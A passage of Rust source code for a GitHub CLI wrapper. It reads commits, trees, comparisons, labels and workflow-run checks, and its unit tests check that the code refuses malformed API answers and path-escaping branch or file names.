        let mut page_args = issue_query_args(repo, list.before_query, pr)?;
        page_args.push("-f".to_string());
        page_args.push(format!("before={before}"));
        let answer: BeforeAnswer<N> = gh_json(
            gh,
            &page_args,
            &format!("a GraphQL response with the earlier {name}"),
        )?;
        pages += 1;
        let Some(pull) = answer.data.repository.pull_request else {
            return Err(parse_error(
                &page_args,
                &format!("the pull request on every page of its {name}"),
            ));
        };
        // GitHub answers `before:` the oldest cursor with an empty page: the start of the list
        // was reached, and everything was read even if `totalCount` counted more.
        if pull.page.nodes.is_empty() {
            break;
        }
        cursor = pull.page.page_info.and_then(|info| info.start_cursor);
        if cursor.as_deref() == Some(before.as_str()) {
            return Err(parse_error(
                &page_args,
                &format!("a new cursor for the {name} before {before}, got the same one again"),
            ));
        }
        nodes.splice(0..0, pull.page.nodes);
    }
    Ok(nodes)
}

#[cfg(test)]
#[cfg(not(macos_check))]
pub(crate) mod case_sensitive {
    use std::collections::BTreeMap;
    use std::sync::Mutex;

    use serde_json::{Value, json};

    use crate::factory::github::gh::finish;
    use crate::factory::github::{Answer, Gh, TrackerError};
    use crate::lock::lock;

    pub(crate) struct CaseSensitive {
        repo: &'static str,
        issues: BTreeMap<u64, (&'static str, Vec<&'static str>)>,
        calls: Mutex<Vec<Vec<String>>>,
    }

    impl CaseSensitive {
        pub(crate) fn new(repo: &'static str) -> Self {
            Self {
                repo,
                issues: BTreeMap::new(),
                calls: Mutex::default(),
            }
        }

        pub(crate) fn with(
            mut self,
            issue: u64,
            state: &'static str,
            labels: &[&'static str],
        ) -> Self {
            self.issues.insert(issue, (state, labels.to_vec()));
            self
        }

        pub(crate) fn calls(&self) -> Vec<Vec<String>> {
            lock(&self.calls).clone()
        }

        fn name_answer(&self, owner: &str, name: &str) -> Answer {
            if self.repo.eq_ignore_ascii_case(&format!("{owner}/{name}")) {
                let found = json!({"data": {"repository": {"nameWithOwner": self.repo}}});
                return Answer::ok(found.to_string());
            }
            Answer::fail(
                1,
                format!("gh: Could not resolve to a Repository with the name '{owner}/{name}'."),
            )
        }

        fn issue_at(&self, url: &str) -> Value {
            let spelled = format!("https://github.com/{}/issues/", self.repo);
            url.strip_prefix(&spelled)
                .and_then(|number| number.parse().ok())
                .and_then(|number: u64| Some((number, self.issues.get(&number)?)))
                .map_or(Value::Null, |(number, (state, labels))| {
                    let nodes: Vec<Value> = labels.iter().map(|l| json!({"name": l})).collect();
                    json!({"number": number, "state": state, "labels": {"nodes": nodes}})
                })
        }
    }

    impl Gh for CaseSensitive {
        fn gh(&self, args: &[String]) -> Result<String, TrackerError> {
            lock(&self.calls).push(args.to_vec());
            let given: BTreeMap<&str, &str> = args
                .iter()
                .skip(3)
                .step_by(2)
                .filter_map(|variable| variable.split_once('='))
                .collect();
            let query = given.get("query").copied().unwrap_or_default();
            let answer = if query.contains("nameWithOwner") {
                self.name_answer(given["owner"], given["name"])
            } else if query.contains("resource(url:") {
                let data: serde_json::Map<String, Value> = given
                    .iter()
                    .filter_map(|(key, url)| Some((key.strip_prefix('u')?, url)))
                    .map(|(number, url)| (format!("i{number}"), self.issue_at(url)))
                    .collect();
                Answer::ok(json!({"data": data}).to_string())
            } else {
                Answer::NotStarted(format!("not a call this fake answers: {args:?}"))
            };
            finish(args, answer)
        }
    }
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct CommitShape {
    pub tree: String,
    pub parents: Vec<String>,
}

pub(super) const COMMIT_ROW: &str = "{sha, tree: .tree.sha, parents: [.parents[].sha]}";
const COMMIT_EXPECTED: &str = "JSON of a commit's id, tree and parents";

#[derive(serde::Deserialize)]
pub(super) struct CommitRow {
    pub(super) sha: String,
    pub(super) tree: String,
    pub(super) parents: Vec<String>,
}

pub(super) fn commit_row(args: &[String], text: &str) -> Result<CommitRow, TrackerError> {
    let row: CommitRow = decode(args, COMMIT_EXPECTED, text)?;
    let whole = [&row.sha, &row.tree]
        .into_iter()
        .chain(&row.parents)
        .all(|id| is_commit_id(id));
    if whole {
        Ok(row)
    } else {
        Err(parse_error(args, COMMIT_EXPECTED))
    }
}

pub(super) fn full_id(id: &str) -> Result<(), TrackerError> {
    if is_commit_id(id) {
        Ok(())
    } else {
        Err(invalid_argument(id, "a full commit id"))
    }
}

pub fn commit_shape<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    sha: &str,
) -> Result<CommitShape, TrackerError> {
    full_id(sha)?;
    let args = vec![
        "api".to_string(),
        format!("repos/{repo}/git/commits/{sha}"),
        "--jq".into(),
        COMMIT_ROW.into(),
    ];
    let row = commit_row(&args, &gh.gh(&args)?)?;
    if !row.sha.eq_ignore_ascii_case(sha) {
        return Err(parse_error(&args, "the commit asked for"));
    }
    Ok(CommitShape {
        tree: row.tree,
        parents: row.parents,
    })
}

const LINKS_ROW: &str =
    r#"{truncated, links: [.tree[] | select(.mode == "120000" or .mode == "160000") | .path]}"#;

#[derive(serde::Deserialize)]
struct RawLinks {
    truncated: bool,
    links: BTreeSet<String>,
}

pub fn tree_links<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    sha: &str,
) -> Result<Option<BTreeSet<String>>, TrackerError> {
    full_id(sha)?;
    let args = vec![
        "api".to_string(),
        format!("repos/{repo}/git/trees/{sha}?recursive=1"),
        "--jq".into(),
        LINKS_ROW.into(),
    ];
    let raw: RawLinks = gh_json(gh, &args, "JSON of the links in a tree")?;
    Ok((!raw.truncated).then_some(raw.links))
}

pub const MAX_COMPARED_FILES: usize = 300;

#[derive(Clone, Debug, PartialEq, Eq, serde::Deserialize)]
pub struct ComparedFile {
    pub filename: String,
    #[serde(default)]
    pub previous_filename: Option<String>,
    pub status: String,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Comparison {
    pub files: Vec<ComparedFile>,
    pub complete: bool,
    pub holds_base: bool,
}

#[derive(serde::Deserialize)]
struct RawComparison {
    merge_base: String,
    files: Vec<ComparedFile>,
}

pub fn compare_commits<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    base: &str,
    head: &str,
) -> Result<Comparison, TrackerError> {
    full_id(base)?;
    full_id(head)?;
    let args = vec![
        "api".to_string(),
        format!("repos/{repo}/compare/{base}...{head}"),
        "--jq".into(),
        "{merge_base: .merge_base_commit.sha, files: [.files | .[] | {filename, previous_filename, status}]}".into(),
    ];
    let raw: RawComparison = gh_json(gh, &args, "JSON of a comparison's base and files")?;
    let unreadable = |file: &ComparedFile| {
        [&file.filename, &file.status]
            .iter()
            .any(|word| word.is_empty())
            || file.previous_filename.as_deref() == Some("")
            || (file.status == "renamed" && file.previous_filename.is_none())
    };
    if raw.files.iter().any(unreadable) {
        return Err(parse_error(&args, "a path and a status for each file"));
    }
    let holds_base = raw.merge_base.eq_ignore_ascii_case(base);
    Ok(Comparison {
        complete: raw.files.len() < MAX_COMPARED_FILES && holds_base,
        holds_base,
        files: raw.files,
    })
}

pub(super) fn plain_label(label: &str) -> Result<(), TrackerError> {
    if label.trim().is_empty() || matches!(label, "." | "..") {
        return Err(invalid_argument(label, "a label's name"));
    }
    Ok(())
}

pub(super) fn held_pull_label<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    pr: u64,
    label: &str,
) -> Result<Option<String>, TrackerError> {
    plain_label(label)?;
    let args = vec![
        "api".to_string(),
        format!("repos/{repo}/issues/{pr}/labels?per_page=100"),
        "--paginate".into(),
        "--jq".into(),
        "[.[].name]".into(),
    ];
    let names: Vec<String> = gh_pages(gh, &args, "JSON arrays of label names")?;
    Ok(names
        .into_iter()
        .find(|name| name.eq_ignore_ascii_case(label)))
}

pub fn has_pull_label<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    pr: u64,
    label: &str,
) -> Result<bool, TrackerError> {
    Ok(held_pull_label(gh, repo, pr, label)?.is_some())
}

pub fn queue_refs<G: Gh + ?Sized>(gh: &G, repo: &str) -> Result<Vec<String>, TrackerError> {
    let args = vec![
        "api".to_string(),
        format!("repos/{repo}/git/matching-refs/heads/foundry-queue?per_page=100"),
        "--paginate".into(),
        "--jq".into(),
        "[.[].ref]".into(),
    ];
    let refs: Vec<String> = gh_pages(gh, &args, "JSON arrays of branch names")?;
    Ok(refs
        .iter()
        .filter_map(|name| name.strip_prefix("refs/heads/"))
        .filter(|name| queue_branch(name).is_ok())
        .map(str::to_owned)
        .collect())
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum RefCheckState {
    NoRun,
    Missing,
    Passed,
    Pending,
    Interrupted,
    Failed,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct RefCheck {
    pub name: String,
    pub state: RefCheckState,
    pub conclusion: String,
    pub run: Option<String>,
}

#[derive(Clone, Debug, PartialEq, Eq, serde::Deserialize)]
pub struct RefRun {
    pub id: u64,
    pub workflow_id: u64,
    pub event: String,
    pub head_sha: String,
    pub head_branch: Option<String>,
    pub same_repo: bool,
    pub status: String,
    pub html_url: String,
}

#[derive(Clone, Debug, PartialEq, Eq, serde::Deserialize)]
pub struct RefJob {
    pub name: String,
    pub status: String,
    pub conclusion: Option<String>,
}

pub(super) struct RefAsked<'a> {
    sha: &'a str,
    event: &'a str,
    branch: &'a str,
    encoded: String,
}

impl<'a> RefAsked<'a> {
    pub(super) fn new(sha: &'a str, event: &'a str, branch: &'a str) -> Result<Self, TrackerError> {
        full_id(sha)?;
        if event.is_empty() || !event.bytes().all(|b| b.is_ascii_lowercase() || b == b'_') {
            return Err(invalid_argument(event, "a workflow event"));
        }
        let encoded = Some(branch)
            .filter(|branch| is_plain_ref_name(branch))
            .and_then(encode_branch)
            .ok_or_else(|| invalid_argument(branch, "a branch name"))?;
        Ok(Self {
            sha,
            event,
            branch,
            encoded,
        })
    }

    fn made(&self, run: &RefRun) -> bool {
        run.same_repo
            && run.event == self.event
            && run.head_branch.as_deref() == Some(self.branch)
            && run.head_sha.eq_ignore_ascii_case(self.sha)
    }

    pub(super) fn judge(
        &self,
        runs: Vec<RefRun>,
        names: &[String],
        mut jobs_of: impl FnMut(&RefRun) -> Result<Vec<RefJob>, TrackerError>,
    ) -> Result<Vec<RefCheck>, TrackerError> {
        let mut newest: BTreeMap<u64, RefRun> = BTreeMap::new();
        for run in runs.into_iter().filter(|run| self.made(run)) {
            let known = newest.entry(run.workflow_id).or_insert_with(|| run.clone());
            if run.id > known.id {
                *known = run;
            }
        }
        let mut read = Vec::new();
        for run in newest.into_values() {
            let jobs = jobs_of(&run)?;
            read.push((run, jobs));
        }
        Ok(names.iter().map(|name| ref_check(name, &read)).collect())
    }
}

fn ref_check(name: &str, runs: &[(RefRun, Vec<RefJob>)]) -> RefCheck {
    let link =
        |run: &RefRun| Some(run.html_url.clone()).filter(|url| crate::git_auth::github_page(url));
    let check = |state, conclusion, run: Option<&RefRun>| RefCheck {
        name: name.to_owned(),
        state,
        conclusion,
        run: run.and_then(link),
    };
    let mut worst: Option<RefCheck> = None;
    for (run, jobs) in runs {
        for job in jobs.iter().filter(|job| job.name == name) {
            let (state, conclusion) = ref_outcome(&job.status, job.conclusion.as_deref());
            if worst.as_ref().is_none_or(|known| state > known.state) {
                worst = Some(check(state, conclusion, Some(run)));
            }
        }
    }
    if let Some(decided) = worst.take_if(|known| known.state > RefCheckState::Missing) {
        return decided;
    }
    if let Some((run, _)) = runs.iter().find(|(run, _)| run.status != "completed") {
        return check(RefCheckState::Pending, run.status.clone(), Some(run));
    }
    worst.unwrap_or_else(|| match runs.first() {
        Some((run, _)) => check(RefCheckState::Missing, String::new(), Some(run)),
        None => check(RefCheckState::NoRun, String::new(), None),
    })
}

fn ref_outcome(status: &str, conclusion: Option<&str>) -> (RefCheckState, String) {
    let (state, word) = actions_outcome(status, conclusion);
    (ref_state(state, conclusion), word)
}

fn ref_state(state: CheckState, conclusion: Option<&str>) -> RefCheckState {
    match state {
        CheckState::Failed if matches!(conclusion, Some("cancelled" | "timed_out")) => {
            RefCheckState::Interrupted
        }
        CheckState::Failed => RefCheckState::Failed,
        CheckState::Pending => RefCheckState::Pending,
        CheckState::Passed => RefCheckState::Passed,
        CheckState::Missing => RefCheckState::Missing,
    }
}

impl From<CheckStatus> for RefCheck {
    fn from(check: CheckStatus) -> Self {
        Self {
            state: ref_state(check.state, Some(&check.conclusion)),
            name: check.name,
            conclusion: check.conclusion,
            run: check.url,
        }
    }
}

pub fn ref_checks<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    sha: &str,
    event: &str,
    branch: &str,
    names: &[String],
) -> Result<Vec<RefCheck>, TrackerError> {
    let asked = RefAsked::new(sha, event, branch)?;
    let args = vec![
        "api".to_string(),
        format!(
            "repos/{repo}/actions/runs?head_sha={sha}&event={event}&branch={}&per_page=100",
            asked.encoded
        ),
        "--paginate".into(),
        "--jq".into(),
        "[.workflow_runs[] | {id, workflow_id, event, head_sha, head_branch, status, html_url, same_repo: (.head_repository.full_name == .repository.full_name)}]".into(),
    ];
    let runs: Vec<RefRun> = gh_pages(gh, &args, "JSON arrays of workflow runs")?;
    asked.judge(runs, names, |run| {
        let args = vec![
            "api".to_string(),
            format!(
                "repos/{repo}/actions/runs/{}/jobs?filter=latest&per_page=100",
                run.id
            ),
            "--paginate".into(),
            "--jq".into(),
            "[.jobs[] | {name, status, conclusion}]".into(),
        ];
        gh_pages(gh, &args, "JSON arrays of a run's jobs")
    })
}

#[cfg(test)]
#[cfg(not(macos_check))]
mod tests {
    use serde_json::{Value, json};

    use super::*;
    use crate::factory::github::gh::command_text;
    use crate::factory::github::{Answer, FakeTracker, Tracker};

    fn args(parts: &[&str]) -> Vec<String> {
        parts.iter().map(|part| part.to_string()).collect()
    }

    #[test]
    fn pages_split_correctly_around_brackets_and_quotes_inside_strings() {
        let pages = "[{\"id\":1,\"body\":\"] [ } \\\" {\"}]\n[{\"id\":3,\"body\":\"s\"}]";
        #[derive(serde::Deserialize)]
        struct Row {
            id: u64,
        }
        let fake = FakeTracker::answering([Answer::ok(pages)]);
        let rows: Vec<Row> = gh_pages(&fake, &args(&["api", "x", "--paginate"]), "rows").unwrap();
        assert_eq!(rows.iter().map(|r| r.id).collect::<Vec<_>>(), vec![1, 3]);
    }

    #[test]
    fn pages_printed_back_to_back_are_read_and_a_page_cut_short_is_a_parse_error() {
        #[derive(Debug, serde::Deserialize)]
        struct Row {
            id: u64,
        }
        let call = args(&["api", "x", "--paginate"]);
        let fake = FakeTracker::answering([Answer::ok("[{\"id\":1}][{\"id\":2}]")]);
        let rows: Vec<Row> = gh_pages(&fake, &call, "rows").unwrap();
        assert_eq!(rows.iter().map(|r| r.id).collect::<Vec<_>>(), vec![1, 2]);
        for cut in ["[{\"id\":1}][{\"id\":2}", "[{\"id\":1}] x", "{\"id\":1}"] {
            let fake = FakeTracker::answering([Answer::ok(cut)]);
            let error = gh_pages::<Row, _>(&fake, &call, "rows").unwrap_err();
            assert!(is_parse(&error), "{cut}: {error}");
        }
    }

    #[test]
    fn empty_paginated_output_is_a_parse_error() {
        #[derive(Debug, serde::Deserialize)]
        struct Row {}
        let fake = FakeTracker::answering([Answer::ok(" \n")]);
        let error =
            gh_pages::<Row, _>(&fake, &args(&["api", "x"]), "JSON arrays of rows").unwrap_err();
        assert_eq!(
            error.to_string(),
            "`gh api x` returned unexpected output: JSON arrays of rows (output was empty)"
        );
    }

    #[test]
    fn a_utc_second_is_exactly_yyyy_mm_dd_thh_mm_ssz() {
        for good in ["2026-10-04T10:13:16Z", "0000-00-00T00:00:00Z"] {
            assert!(is_utc_second(good), "{good}");
        }
        for bad in [
            "2026-10-04T10:13:16.000Z",
            "2026-10-04T10:13:16+00:00",
            "2026-10-04 10:13:16Z",
            "2026-10-04T10:13:16z",
            "2026-1-04T10:13:16Z",
            "",
            "2026-10-04T10:13:1٦Z",
        ] {
            assert!(!is_utc_second(bad), "{bad}");
        }
    }

    #[test]
    fn a_graphql_call_for_a_repo_that_is_not_owner_name_is_a_parse_error() {
        assert_eq!(
            issue_query_args("softfac", "query", 6)
                .unwrap_err()
                .to_string(),
            "`gh api graphql` returned unexpected output: a repo written as owner/name, got `softfac`"
        );
        assert_eq!(
            issue_query_args("rawphp/softfac", "q", 6).unwrap(),
            args(&[
                "api",
                "graphql",
                "-f",
                "query=q",
                "-f",
                "owner=rawphp",
                "-f",
                "name=softfac",
                "-F",
                "number=6"
            ])
        );
    }

    const REPO: &str = "rawphp/softfac";
    const BASE_SHA: &str = "9f8e7d6c5b4a39281706f5e4d3c2b1a098765432";
    const FILE_SHA: &str = BASE_SHA;
    const CONFIG_TEXT: &str = "factory:\n  instructors: [tomkaczocha]\n  base: main\n";
    const CONFIG_B64: &str =
        "ZmFjdG9yeToKICBpbnN0cnVjdG9yczogW3RvbWthY3pvY2hhXQogIGJhc2U6IG1haW4K\n";
    const HEAD_SHA: &str = "4f1c2d3e4a5b60718293a4b5c6d7e8f901234567";

    fn is_parse(error: &TrackerError) -> bool {
        matches!(
            error,
            TrackerError::Other {
                kind: OtherKind::Parse,
                ..
            }
        )
    }

    fn is_refused(error: &TrackerError) -> bool {
        matches!(
            error,
            TrackerError::Other {
                kind: OtherKind::InvalidArgument,
                ..
            }
        )
    }

    fn is_failed(error: &TrackerError) -> bool {
        matches!(
            error,
            TrackerError::Other {
                kind: OtherKind::Failed,
                ..
            }
        )
    }

    fn ref_reply(sha: &str) -> String {
        format!(
            "{{\"ref\":\"refs/heads/main\",\"node_id\":\"REF_x\",\"url\":\"https://api.github.com/repos/rawphp/softfac/git/refs/heads/main\",\"object\":{{\"sha\":\"{sha}\",\"type\":\"commit\",\"url\":\"https://api.github.com/repos/rawphp/softfac/git/commits/{sha}\"}}}}"
        )
    }

    fn file_reply(kind: &str, encoding: &str, size: u64, content: &str) -> String {
        serde_json::json!({
            "name": "config.yml",
            "path": ".dw/config.yml",
            "sha": "abc",
            "size": size,
            "url": "https://api.github.com/repos/rawphp/softfac/contents/.dw/config.yml?ref=main",
            "type": kind,
            "content": content,
            "encoding": encoding,
            "_links": {"self": "x"},
        })
        .to_string()
    }

    fn encode_base64(bytes: &[u8]) -> String {
        const TABLE: &[u8; 64] =
            b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut out = String::new();
        for chunk in bytes.chunks(3) {
            let n = chunk
                .iter()
                .enumerate()
                .fold(0u32, |n, (i, b)| n | (u32::from(*b) << (16 - 8 * i)));
            for i in 0..4 {
                if i <= chunk.len() {
                    out.push(TABLE[((n >> (18 - 6 * i)) & 63) as usize] as char);
                } else {
                    out.push('=');
                }
            }
        }
        out
    }

    #[test]
    fn branch_tip_reads_the_full_commit_id_of_the_branch_with_the_exact_call() {
        let fake = FakeTracker::answering([Answer::ok(ref_reply(BASE_SHA))]);
        assert_eq!(branch_tip(&fake, REPO, "main").unwrap(), BASE_SHA);
        assert_eq!(
            fake.calls(),
            vec![args(&["api", "repos/rawphp/softfac/git/ref/heads/main"])]
        );
    }

    #[test]
    fn branch_tip_keeps_slashes_in_the_branch_and_encodes_everything_else() {
        let fake = FakeTracker::answering([
            Answer::ok(ref_reply(BASE_SHA)),
            Answer::ok(ref_reply(BASE_SHA)),
        ]);
        branch_tip(&fake, REPO, "release/1.0").unwrap();
        branch_tip(&fake, REPO, "a b?c#d%e").unwrap();
        let calls = fake.calls();
        assert_eq!(
            calls[0][1],
            "repos/rawphp/softfac/git/ref/heads/release/1.0"
        );
        assert_eq!(
            calls[1][1],
            "repos/rawphp/softfac/git/ref/heads/a%20b%3Fc%23d%25e"
        );
    }

    #[test]
    fn branch_tip_refuses_an_answer_that_is_not_a_commit_id_or_not_a_commit() {
        let tag = ref_reply(&BASE_SHA.to_uppercase()).replace("commit", "tag");
        for answer in [
            ref_reply("main"),
            ref_reply("9f8e7d6c5b4a3928"),
            tag,
            "{\"object\":{\"type\":\"commit\"}}".to_string(),
            "[]".to_string(),
            "not json".to_string(),
        ] {
            let fake = FakeTracker::answering([Answer::ok(answer.clone())]);
            let error = branch_tip(&fake, REPO, "main").unwrap_err();
            assert!(is_parse(&error), "{answer}: {error}");
        }
    }

    #[test]
    fn branch_tip_accepts_a_64_digit_id() {
        let sha = "a".repeat(64);
        let fake = FakeTracker::answering([Answer::ok(ref_reply(&sha))]);
        assert_eq!(branch_tip(&fake, REPO, "main").unwrap(), sha);
    }

    #[test]
    fn branch_tip_refuses_a_branch_name_that_could_leave_the_refs_path_with_no_call() {
        for branch in ["", "..", "../x", "a/../b", "./x", "/x", "x//y", "x/"] {
            let fake = FakeTracker::answering([Answer::ok(ref_reply(BASE_SHA))]);
            let error = branch_tip(&fake, REPO, branch).unwrap_err();
            assert!(is_refused(&error), "{branch}: {error}");
            assert!(fake.calls().is_empty(), "{branch}");
        }
    }

    #[test]
    fn branch_tip_of_a_branch_that_is_not_there_is_the_gh_failure() {
        let fake = FakeTracker::answering([Answer::fail(1, "gh: Not Found (HTTP 404)")]);
        let error = branch_tip(&fake, REPO, "gone").unwrap_err();
        assert!(matches!(error, TrackerError::NotFound { .. }), "{error}");
    }

    #[test]
    fn default_branch_reads_the_repo_from_the_api_with_the_exact_call() {
        let fake = FakeTracker::answering([Answer::ok(
            "{\"id\":1,\"name\":\"softfac\",\"full_name\":\"rawphp/softfac\",\"default_branch\":\"main\",\"private\":true}",
        )]);
        assert_eq!(default_branch(&fake, REPO).unwrap(), "main");
        assert_eq!(fake.calls(), vec![args(&["api", "repos/rawphp/softfac"])]);
    }

    #[test]
    fn default_branch_refuses_an_answer_without_one() {
        for answer in [
            "{\"name\":\"softfac\"}",
            "{\"default_branch\":\"\"}",
            "{\"default_branch\":null}",
            "[]",
            "no",
        ] {
            let fake = FakeTracker::answering([Answer::ok(answer)]);
            let error = default_branch(&fake, REPO).unwrap_err();
            assert!(is_parse(&error), "{answer}: {error}");
        }
    }

    #[test]
    fn file_at_reads_a_file_at_a_commit_with_the_exact_call_and_decodes_it() {
        let fake =
            FakeTracker::answering([Answer::ok(file_reply("file", "base64", 51, CONFIG_B64))]);
        assert_eq!(
            file_at(&fake, REPO, ".dw/config.yml", FILE_SHA).unwrap(),
            CONFIG_TEXT
        );
        assert_eq!(
            fake.calls(),
            vec![args(&[
                "api",
                &format!("repos/rawphp/softfac/contents/.dw/config.yml?ref={FILE_SHA}")
            ])]
        );
    }

    #[test]
    fn file_at_decodes_content_wrapped_over_several_lines_and_padded() {
        let b64 = "YWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFh\nYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYWFhYQo=\n";
        let fake = FakeTracker::answering([Answer::ok(file_reply("file", "base64", 101, b64))]);
        assert_eq!(
            file_at(&fake, REPO, ".dw/config.yml", FILE_SHA).unwrap(),
            format!("{}\n", "a".repeat(100))
        );
    }

    #[test]
    fn file_at_refuses_a_file_over_the_size_cap_even_when_its_content_is_whole() {
        // The size check must refuse it on its own: the content matches the stated size.
        let size = MAX_FILE_BYTES + 1;
        let content = encode_base64("a".repeat(size as usize).as_bytes());
        let fake =
            FakeTracker::answering([Answer::ok(file_reply("file", "base64", size, &content))]);
        let error = file_at(&fake, REPO, ".dw/config.yml", FILE_SHA).unwrap_err();
        assert!(is_parse(&error), "{error}");
        assert!(error.to_string().contains("it is too big"), "{error}");
    }

    #[test]
    fn file_at_refuses_what_is_not_a_plain_complete_file() {
        for answer in [
            // A directory is a JSON array.
            "[{\"type\":\"file\",\"name\":\"config.yml\"}]".to_string(),
            file_reply("symlink", "base64", 51, CONFIG_B64),
            file_reply("submodule", "base64", 51, CONFIG_B64),
            // A file over 1 MB comes with no content and the encoding `none`.
            file_reply("file", "none", 2_000_000, ""),
            // Under the size cap, but the content is not base64 even though it reads like it.
            file_reply("file", "none", 51, CONFIG_B64),
            file_reply("file", "utf-8", 51, CONFIG_B64),
            // The size says more than the content holds: truncated.
            file_reply("file", "base64", 5_000, CONFIG_B64),
            file_reply("file", "base64", 10, CONFIG_B64),
            // Over the size this reader accepts, whatever the content says.
            file_reply("file", "base64", MAX_FILE_BYTES + 1, CONFIG_B64),
            // Not base64, not UTF-8.
            file_reply("file", "base64", 51, "!!!not base64!!!"),
            file_reply("file", "base64", 3, "//4K\n"),
            "not json".to_string(),
        ] {
            let fake = FakeTracker::answering([Answer::ok(answer.clone())]);
            let error = file_at(&fake, REPO, ".dw/config.yml", FILE_SHA).unwrap_err();
            assert!(is_parse(&error), "{answer}: {error}");
        }
    }

    #[test]
    fn file_at_refuses_base64_whose_padding_does_not_fit_its_length() {
        // `YQ==` is "a" and `YWI=` is "ab". One `=` after two characters, or two after three,
        // is not base64.
        for (b64, size) in [("YQ=", 1), ("YWI==", 2), ("YQ", 1), ("YQ==YQ==", 2)] {
            let fake =
                FakeTracker::answering([Answer::ok(file_reply("file", "base64", size, b64))]);
            let error = file_at(&fake, REPO, ".dw/config.yml", FILE_SHA).unwrap_err();
            assert!(is_parse(&error), "{b64}: {error}");
        }
        for (b64, want) in [("YQ==", "a"), ("YWI=", "ab")] {
            let fake = FakeTracker::answering([Answer::ok(file_reply(
                "file",
                "base64",
                want.len() as u64,
                b64,
            ))]);
            assert_eq!(
                file_at(&fake, REPO, ".dw/config.yml", FILE_SHA).unwrap(),
                want
            );
        }
    }

    #[test]
    fn file_at_refuses_base64_whose_padding_bits_are_not_zero() {
        // `YR==` fits its padding and its length, but its four leftover bits are not zero.
        let fake = FakeTracker::answering([Answer::ok(file_reply("file", "base64", 1, "YR=="))]);
        let error = file_at(&fake, REPO, ".dw/config.yml", FILE_SHA).unwrap_err();
        assert!(is_parse(&error), "{error}");
    }

    #[test]
    fn file_at_makes_no_call_for_a_ref_that_is_not_a_full_commit_id_or_a_path_that_could_leave() {
        for (path, sha) in [
            (".dw/config.yml", "main"),
            (".dw/config.yml", "9f8e7d6c"),
            (".dw/config.yml", "9f8e7d6c5b4a39281706f5e4d3c2b1a09876543g"),
            ("../x", FILE_SHA),
            ("a//b", FILE_SHA),
            ("", FILE_SHA),
            ("a b", FILE_SHA),
            ("a?ref=main", FILE_SHA),
        ] {
            let fake =
                FakeTracker::answering([Answer::ok(file_reply("file", "base64", 51, CONFIG_B64))]);
            let error = file_at(&fake, REPO, path, sha).unwrap_err();
            assert!(is_refused(&error), "{path} {sha}: {error}");
            assert!(fake.calls().is_empty(), "{path} {sha}");
        }
    }

    #[test]
    fn file_at_of_a_file_that_is_not_there_is_the_gh_failure() {
        let fake = FakeTracker::answering([Answer::fail(1, "gh: Not Found (HTTP 404)")]);
        let error = file_at(&fake, REPO, ".dw/config.yml", FILE_SHA).unwrap_err();
        assert!(matches!(error, TrackerError::NotFound { .. }), "{error}");
    }

    // The listings and one issue.

    const LIST_ONE: &str = "[{\"assignees\":[{\"id\":\"MDQ6VXNlcjE=\",\"login\":\"rawphp\",\"name\":\"Tom\"}],\"labels\":[{\"id\":\"LA_1\",\"name\":\"factory:needs-info\",\"description\":\"d\",\"color\":\"d93f0b\"}],\"number\":6,\"title\":\"GitHub client\"}]";
    const LIST_MANY: &str = "[{\"assignees\":[],\"labels\":[],\"number\":6,\"title\":\"GitHub client\"},{\"assignees\":[{\"login\":\"a\"},{\"login\":\"b\"}],\"labels\":[{\"name\":\"factory:ready\"},{\"name\":\"Postponed\"}],\"number\":9,\"title\":\"Daemon loop\"}]";
    const ISSUE_VIEW: &str = "{\"assignees\":[{\"login\":\"rawphp\"}],\"author\":{\"id\":\"MDQ6VXNlcjE=\",\"is_bot\":false,\"login\":\"tomkaczocha\",\"name\":\"Tom\"},\"body\":\"Build the runner.\\n\\n- one\\n- two\",\"labels\":[{\"name\":\"factory:ready\"},{\"name\":\"phase:1\"}],\"number\":10,\"state\":\"OPEN\",\"title\":\"Build step\"}";

    fn listing_of(count: u64) -> String {
        let rows: Vec<String> = (1..=count)
            .rev()
            .map(|n| {
                format!("{{\"assignees\":[],\"labels\":[],\"number\":{n},\"title\":\"issue {n}\"}}")
            })
            .collect();
        format!("[{}]", rows.join(","))
    }

    fn issue_json(labels: &[&str], assignees: &[&str], body: &str) -> String {
        let assignees: Vec<String> = assignees
            .iter()
            .map(|n| format!("{{\"login\":\"{n}\"}}"))
            .collect();
        let labels: Vec<String> = labels
            .iter()
            .map(|n| format!("{{\"name\":\"{n}\"}}"))
            .collect();
        format!(
            "{{\"assignees\":[{}],\"author\":null,\"body\":{body},\"labels\":[{}],\"number\":10,\"state\":\"OPEN\",\"title\":\"Build step\"}}",
            assignees.join(","),
            labels.join(",")
        )
    }

    fn issue_view_call(number: &str) -> Vec<String> {
        args(&[
            "issue",
            "view",
            number,
            "--repo",
            REPO,
            "--json",
            "number,title,body,labels,assignees,state,author",
        ])
    }

    #[test]
    fn list_issues_with_none() {
        let fake = FakeTracker::answering([Answer::ok("[]")]);
        let issues = list_issues(&fake, REPO, State::Ready).unwrap();
        assert_eq!(
            issues,
            Listing {
                items: vec![],
                cut: false
            }
        );
        assert_eq!(
            fake.calls(),
            vec![args(&[
                "issue",
                "list",
                "--repo",
                REPO,
                "--state",
                "open",
                "--label",
                "factory:ready",
                "--limit",
                "201",
                "--json",
                "number,title,assignees,labels",
            ])]
        );
    }

    #[test]
    fn a_spawn_failure_is_a_spawn_error_carrying_the_args() {
        let fake = FakeTracker::answering([Answer::NotStarted("gh not found".into())]);
        let error = list_issues(&fake, REPO, State::Ready).unwrap_err();
        assert_eq!(
            fake.calls()[0][..4],
            args(&["issue", "list", "--repo", REPO])[..]
        );
        let message = error.to_string();
        assert!(
            message.contains("gh issue list --repo rawphp/softfac"),
            "{message}"
        );
        assert!(message.contains("gh not found"), "{message}");
    }

    #[test]
    fn list_issues_with_one_ignores_unknown_fields() {
